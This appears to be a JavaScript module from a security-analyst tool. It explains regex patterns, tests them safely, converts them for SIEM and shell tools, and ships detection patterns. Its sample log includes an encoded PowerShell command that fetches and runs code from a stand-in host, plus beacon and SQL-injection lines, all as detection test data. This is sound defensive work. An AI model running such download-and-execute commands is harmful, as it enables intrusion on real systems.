/* Regex: explain, test safely, translate between tools */
(function (root) {
  const CF = root.CF;
  const ESC = { d: 'any digit (0-9)', D: 'anything except a digit', w: 'a letter, digit or underscore', W: 'anything except a letter, digit or underscore', s: 'a space, tab or line break', S: 'anything except white space', b: 'a word edge (no characters are used up)', B: 'not a word edge', n: 'a new line', t: 'a tab', r: 'a carriage return' };
  function quant(p, i) {
    const m = /^(\*|\+|\?|\{(\d+)(,(\d*))?\})([?+]?)/.exec(p.slice(i)); if (!m) return null;
    let t = m[1] === '*' ? 'zero or more times' : m[1] === '+' ? 'one or more times' : m[1] === '?' ? 'optional (zero or one time)' : m[3] === undefined ? `exactly ${m[2]} times` : m[4] ? `${m[2]} to ${m[4]} times` : `${m[2]} or more times`;
    if (m[5] === '?') t += ', as few as possible'; if (m[5] === '+') t += ', never giving any back';
    return { len: m[0].length, t };
  }
  function klass(c) {
    const neg = c[1] === '^', body = c.slice(neg ? 2 : 1, -1), parts = []; const re = /\\x[0-9a-f]{2}|\\.|[^\\]-(?:\\.|[^\\\]])|[\s\S]/gi; let m, lit = '';
    while ((m = re.exec(body))) {
      if (m[0].length === 3 && m[0][1] === '-') parts.push(`${m[0][0]} to ${m[0][2]}`);
      else if (m[0][0] === '\\' && ESC[m[0][1]]) parts.push(ESC[m[0][1]]);
      else lit += m[0].replace(/^\\/, '');
    }
    if (lit) parts.push([...lit].map(x => x === ' ' ? 'space' : x).join(' '));
    return `${neg ? 'any one character except' : 'any one of'}: ${parts.join(', ')}`;
  }
  /* list of {code, text, depth} */
  CF.explainRegex = (p) => {
    const out = []; let i = 0, depth = 0, g = 0; const stack = [];
    const push = (code, text) => {
      i += code.length; const q = quant(p, i);
      if (q) { out.push({ code: code + p.substr(i, q.len), text: `${text}, ${q.t}`, depth }); i += q.len; } else out.push({ code, text, depth });
    };
    while (i < p.length) {
      const r = p.slice(i), c = r[0]; let m;
      if ((m = /^\(\?([imsx]+)\)/.exec(r))) push(m[0], m[1].includes('i') ? 'ignore upper and lower case from here' : `turn on the options "${m[1]}"`);
      else if ((m = /^\((\?(?:P?<([A-Za-z_]\w*)>|:|=|!|<=|<!))?/.exec(r)) && c === '(') {
        const k = m[1] || ''; let t;
        if (m[2]) { t = `start of a group saved as "${m[2]}"`; g++; } else if (!k) t = `start of group ${++g}, which is saved`;
        else t = { '?:': 'start of a group that is not saved', '?=': 'only if this comes next (lookahead)', '?!': 'only if this does NOT come next (negative lookahead)', '?<=': 'only if this came just before (lookbehind)', '?<!': 'only if this did NOT come just before (negative lookbehind)' }[k];
        out.push({ code: m[0], text: t, depth }); i += m[0].length; depth++;
      } else if (c === ')') { depth = Math.max(0, depth - 1); push(')', 'end of the group'); }
      else if ((m = /^\[\^?\]?(?:\\.|[^\]\\])*\]/.exec(r))) push(m[0], klass(m[0]));
      else if (c === '\\') {
        if ((m = /^\\x([0-9a-f]{2})/i.exec(r))) push(m[0], `the character with hex code ${m[1]}`);
        else if (/[1-9]/.test(r[1] || '')) push(r.slice(0, 2), `the same text that group ${r[1]} matched`);
        else push(r.slice(0, 2), ESC[r[1]] || `a real "${r[1] || ''}" character`);
      } else if (c === '.') push('.', 'any one character');
      else if (c === '^') push('^', 'the start of the line'); else if (c === '$') push('$', 'the end of the line');
      else if (c === '|') { out.push({ code: '|', text: 'OR: match what is on the left or on the right', depth }); i++; }
      else { m = /^[^\\()[\].^$|*+?{}]+(?![*+?{])|^[\s\S]/.exec(r); push(m[0], `the text "${m[0].replace(/ /g, '\u00b7')}"`); }
    }
    return out;
  };
  /* accept (?P<name>) and a leading (?i), which JavaScript does not */
  CF.toJsRegex = (p, flags) => {
    let f = flags || ''; const m = /^\(\?([ims]+)\)/.exec(p); if (m) { p = p.slice(m[0].length); [...m[1]].forEach(x => { if (!f.includes(x)) f += x; }); }
    return { p: p.replace(/\(\?P</g, '(?<'), f };
  };
  const run = (p, f, text) => {
    const re = new RegExp(p, f.includes('g') ? f : f + 'g'), out = []; let m;
    while ((m = re.exec(text)) && out.length < 2000) { out.push({ at: m.index, text: m[0], groups: m.slice(1), named: m.groups ? { ...m.groups } : null }); if (!m[0]) re.lastIndex++; }
    return out;
  };
  CF.matchSync = (p, f, text) => { const j = CF.toJsRegex(p, f); return run(j.p, j.f, text); };
  /* runs in a worker, so a pattern that never finishes can be stopped */
  CF.matchSafe = (p, f, text) => new Promise((ok, bad) => {
    const j = CF.toJsRegex(p, f);
    try { new RegExp(j.p, j.f); } catch (e) { return bad(new Error(e.message.replace(/^Invalid regular expression: /, ''))); }
    let w, url;
    try { url = URL.createObjectURL(new Blob([`const run=${run.toString()};onmessage=e=>postMessage(run(...e.data))`], { type: 'text/javascript' })); w = new Worker(url); }
    catch (e) { return ok(run(j.p, j.f, text)); }
    const end = () => { clearTimeout(t); w.terminate(); URL.revokeObjectURL(url); };
    const t = setTimeout(() => { end(); bad(new Error('Stopped after 2 seconds. This pattern has to try too many combinations ("catastrophic backtracking"). Look for a repeat inside a repeat, such as (a+)+.')); }, 2000);
    w.onmessage = e => { end(); ok(e.data); };
    w.onerror = () => { end(); ok(run(j.p, j.f, text)); };
    w.postMessage([j.p, j.f, text]);
  });
  CF.regexTools = (p, ci) => {
    const js = CF.toJsRegex(p, ci ? 'i' : ''), i = js.f.includes('i') ? '(?i)' : '', py = js.p.replace(/\(\?<([A-Za-z_])/g, '(?P<$1'), pc = js.p;
    const named = /\(\?<([A-Za-z_]\w*)>/.exec(pc), look = /\(\?(?:=|!|<=|<!)/.test(pc), back = /\\[1-9]/.test(pc), grp = /(^|[^\\])\((?!\?)/.test(pc) || named;
    const sq = (s) => s.replace(/'/g, "'\\''"), re2 = look || back ? 'KQL uses the RE2 engine. Lookaround and back-references do not work there, so rewrite that part.' : '';
    return [
      { tool: 'Splunk: extract', code: `| rex field=_raw "${CF.spl.reQ(i + pc)}"`, tip: named ? 'Each named group becomes a field.' : 'rex needs a named group such as (?<ip>...), or it extracts nothing.', bad: !named },
      { tool: 'Splunk: filter', code: `| regex _raw="${CF.spl.reQ(i + pc)}"`, tip: 'Keeps matching events only. It does not create fields.' },
      { tool: 'KQL: extract', code: `| extend found = extract(@"${(i + (grp ? py : `(${py})`)).replace(/"/g, '""')}", 1, RawText)`, tip: re2 || 'The number is the group to return. Replace RawText with your column.', bad: !!re2 },
      { tool: 'KQL: filter', code: `| where RawText matches regex @"${(i + py).replace(/"/g, '""')}"`, tip: re2 || 'Use has or contains when you can, because they are much faster.', bad: !!re2 },
      { tool: 'Sigma', code: `FieldName|re${i ? '|i' : ''}: '${pc.replace(/'/g, "''")}'`, tip: look || back ? 'Sigma rules should avoid lookaround and back-references, because many SIEMs cannot run them.' : 'Case-sensitive unless you add |i.', bad: look || back },
      { tool: 'Python', code: `re.findall(r"${(i + py).replace(/"/g, '\\"')}", text)`, tip: 'Named groups are written (?P<name>...). findall returns only the groups when the pattern has any.' },
      { tool: 'PowerShell', code: `Select-String -Path .\\app.log -Pattern '${pc.replace(/'/g, "''")}'${i ? '' : ' -CaseSensitive'}`, tip: 'Select-String and -match ignore case by default.' },
      { tool: 'Bash', code: `grep -oP${i ? 'i' : ''} '${sq(pc)}' app.log`, tip: '-P turns on Perl-style patterns such as \\d. -o prints only the matching part. macOS grep has no -P.' }
    ];
  };
  CF.REGEX_LIB = [
    { n: 'IPv4 address', p: String.raw`\b(?:(?:25[0-5]|2[0-4]\d|1?\d?\d)\.){3}(?:25[0-5]|2[0-4]\d|1?\d?\d)\b`, d: 'Each part is limited to 0-255.' },
    { n: 'Domain name', p: String.raw`\b(?:[a-zA-Z0-9](?:[a-zA-Z0-9-]{0,61}[a-zA-Z0-9])?\.)+[a-zA-Z]{2,24}\b`, d: 'Also matches file names such as cmd.exe, so review the results.' },
    { n: 'URL', p: String.raw`https?://[^\s"'<>]+`, d: 'Stops at a space, quote or angle bracket.' },
    { n: 'Email address', p: String.raw`\b[\w.+-]+@[\w-]+(?:\.[\w-]+)+\b`, d: 'Good enough for logs.' },
    { n: 'MD5 hash', p: String.raw`\b[a-fA-F0-9]{32}\b`, d: '32 hex characters.' },
    { n: 'SHA-1 hash', p: String.raw`\b[a-fA-F0-9]{40}\b`, d: '40 hex characters.' },
    { n: 'SHA-256 hash', p: String.raw`\b[a-fA-F0-9]{64}\b`, d: '64 hex characters.' },
    { n: 'Windows event ID', p: String.raw`\bEvent(?:ID|Code)[=:\s]+(?<event_id>\d{1,5})\b`, d: 'Saves the number as event_id.' },
    { n: 'Failed SSH login', p: String.raw`Failed password for (?:invalid user )?(?<user>\S+) from (?<src_ip>\S+) port (?<port>\d+)`, d: 'Pulls out user, address and port.' },
    { n: 'Encoded PowerShell', p: String.raw`(?i)-e(?:nc|ncodedcommand|c)?\s+(?<b64>[A-Za-z0-9+/=]{20,})`, d: 'Finds -e, -ec, -enc and -EncodedCommand.' },
    { n: 'Base64 blob', p: String.raw`(?:[A-Za-z0-9+/]{4}){10,}(?:[A-Za-z0-9+/]{2}==|[A-Za-z0-9+/]{3}=)?`, d: 'At least 40 characters, to avoid normal words.' },
    { n: 'Windows file path', p: String.raw`\b[A-Za-z]:\\(?:[^\\/:*?"<>|\r\n]+\\)*[^\\/:*?"<>|\r\n\s]+`, d: 'Drive letter, folders and file.' },
    { n: 'Registry key', p: String.raw`\bHK(?:LM|CU|CR|U|CC|EY_[A-Z_]+)\\[^\s"]+`, d: 'Short and long names.' },
    { n: 'MAC address', p: String.raw`\b(?:[0-9A-Fa-f]{2}[:-]){5}[0-9A-Fa-f]{2}\b`, d: 'With : or - between pairs.' },
    { n: 'CVE number', p: String.raw`\bCVE-\d{4}-\d{4,7}\b`, d: 'Vulnerability IDs.' },
    { n: 'Web server log line', p: String.raw`^(?<ip>\S+) \S+ \S+ \[(?<time>[^\]]+)\] "(?<method>[A-Z]+) (?<uri>\S+)[^"]*" (?<status>\d{3}) (?<bytes>\S+)`, d: 'Apache and Nginx access logs.' }
  ];
  CF.REGEX_SAMPLE = `Dec 20 09:14:02 web01 sshd[2211]: Failed password for root from 203.0.113.45 port 52144 ssh2
Dec 20 09:14:05 web01 sshd[2211]: Failed password for invalid user admin from 203.0.113.45 port 52150 ssh2
Dec 20 09:15:30 web01 sshd[2290]: Accepted password for analyst1 from 10.0.0.12 port 40022 ssh2
203.0.113.45 - - [20/Dec/2026:09:20:11 +0530] "GET /index.php?id=1%27 HTTP/1.1" 500 1024
EventCode=4625 Account=svc_backup Workstation=WS-042 Source=198.51.100.7
powershell.exe -NoP -enc SQBFAFgAIAAoAEkAVwBSACAAaAB0AHQAcAA6AC8ALwBlAHYAaQBsAC4AZQB4AGEAbQBwAGwAZQApAA==
Dropped C:\\Users\\Public\\update.exe md5=44d88612fea8a8f36de82e1278abb02f
Beacon to http://evil.example/gate.php and cdn.bad-site.example`.replace(/\\\\/g, '\\');
})(globalThis);
